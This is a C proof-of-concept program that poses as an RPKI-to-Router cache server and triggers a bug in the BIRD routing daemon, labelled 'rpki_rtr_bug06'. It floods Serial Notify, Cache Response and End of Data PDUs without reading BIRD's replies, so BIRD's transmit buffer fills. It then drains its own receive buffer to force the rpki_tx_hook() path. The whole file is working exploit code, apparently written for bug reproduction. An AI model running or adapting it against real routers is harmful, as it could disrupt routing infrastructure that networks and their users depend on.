#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

static int send_all(int fd, const void *buf, size_t len) {
  const uint8_t *p = (const uint8_t *)buf;
  while (len > 0) {
    ssize_t n = write(fd, p, len);
    if (n < 0) {
      if (errno == EINTR) continue;
      return -1;
    }
    p += n;
    len -= (size_t)n;
  }
  return 0;
}

static int recv_exact(int fd, void *buf, size_t len) {
  uint8_t *p = (uint8_t *)buf;
  while (len > 0) {
    ssize_t n = read(fd, p, len);
    if (n < 0) {
      if (errno == EINTR) continue;
      return -1;
    }
    if (n == 0) return 0;
    p += n;
    len -= (size_t)n;
  }
  return 1;
}

static void put_be16(uint8_t *p, uint16_t v) {
  p[0] = (uint8_t)(v >> 8);
  p[1] = (uint8_t)(v & 0xff);
}

static void put_be32(uint8_t *p, uint32_t v) {
  p[0] = (uint8_t)(v >> 24);
  p[1] = (uint8_t)((v >> 16) & 0xff);
  p[2] = (uint8_t)((v >> 8) & 0xff);
  p[3] = (uint8_t)(v & 0xff);
}

int main(int argc, char **argv) {
  if (argc < 3) {
    fprintf(stderr, "Usage: %s <bind_ip> <port>\n", argv[0]);
    return 1;
  }
  int lfd = socket(AF_INET, SOCK_STREAM, 0);
  if (lfd < 0) { perror("socket"); return 1; }
  int one = 1;
  setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  int rcvbuf = 4096;
  setsockopt(lfd, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf));

  struct sockaddr_in sa;
  memset(&sa, 0, sizeof(sa));
  sa.sin_family = AF_INET;
  sa.sin_port = htons((uint16_t)atoi(argv[2]));
  inet_pton(AF_INET, argv[1], &sa.sin_addr);
  if (bind(lfd, (struct sockaddr *)&sa, sizeof(sa)) < 0) { perror("bind"); return 1; }
  if (listen(lfd, 4) < 0) { perror("listen"); return 1; }

  int cfd = accept(lfd, NULL, NULL);
  if (cfd < 0) { perror("accept"); return 1; }

  // Read Reset Query (8 bytes)
  uint8_t hdr[8];
  if (recv_exact(cfd, hdr, 8) <= 0) return 1;
  uint8_t ver = (hdr[0] <= 1) ? hdr[0] : 1;

  // Send Cache Response + End of Data (serial=1)
  uint8_t cr[8] = { ver, 3, 0, 1, 0, 0, 0, 8 };
  uint8_t eod[24] = { ver, 7, 0, 1, 0, 0, 0, 24, 0, 0, 0, 1,
                      0, 0, 0x0e, 0x10, 0, 0, 0x02, 0x58, 0, 0, 0x1c, 0x20 };
  if (send_all(cfd, cr, sizeof(cr)) < 0) return 1;
  if (send_all(cfd, eod, (ver == 0) ? 12 : 24) < 0) return 1;
  fprintf(stderr, "[rpki_rtr_bug06] initial sync done; sending Serial Notify burst without reading\n");

  // Stop reading so BIRD's TCP send buffer fills and hits EAGAIN on Serial Query writes.
  // Each Serial Notify with new serial causes BIRD (in ESTABLISHED/SYNC_START) to send a 12-byte Serial Query.
  // Note: rpki_handle_serial_notify_pdu only sends Serial Query when state != SYNC_START,
  // so alternate Cache Response + End of Data (serial=k) and Serial Notify (serial=k+1),
  // OR send a burst of Serial Notify + Cache Response + EOD pairs!
  // Wait: even simpler, send Cache Response + EOD(serial=k) + Serial Notify(serial=k+1) in a tight burst
  // WITHOUT reading BIRD's Serial Queries — each pair makes BIRD transition ESTABLISHED -> SYNC_START
  // and call rpki_send_serial_query() -> sk_send(12 bytes)!
  for (uint32_t k = 2; k <= 150000; k++) {
    uint8_t sn[12] = { ver, 0, 0, 1, 0, 0, 0, 12, 0, 0, 0, 0 };
    put_be32(sn + 8, k);
    put_be32(eod + 8, k);
    if (send_all(cfd, sn, sizeof(sn)) < 0) break;
    if (send_all(cfd, cr, sizeof(cr)) < 0) break;
    if (send_all(cfd, eod, (ver == 0) ? 12 : 24) < 0) break;
  }

  // Wait briefly for BIRD to hit EAGAIN on its TX buffer, then drain our RX buffer so POLLOUT fires!
  usleep(200000);
  fprintf(stderr, "[rpki_rtr_bug06] draining RX buffer to trigger POLLOUT -> rpki_tx_hook()\n");
  uint8_t sink[4096];
  for (;;) {
    ssize_t n = read(cfd, sink, sizeof(sink));
    if (n <= 0) break;
  }
  close(cfd);
  close(lfd);
  return 0;
}
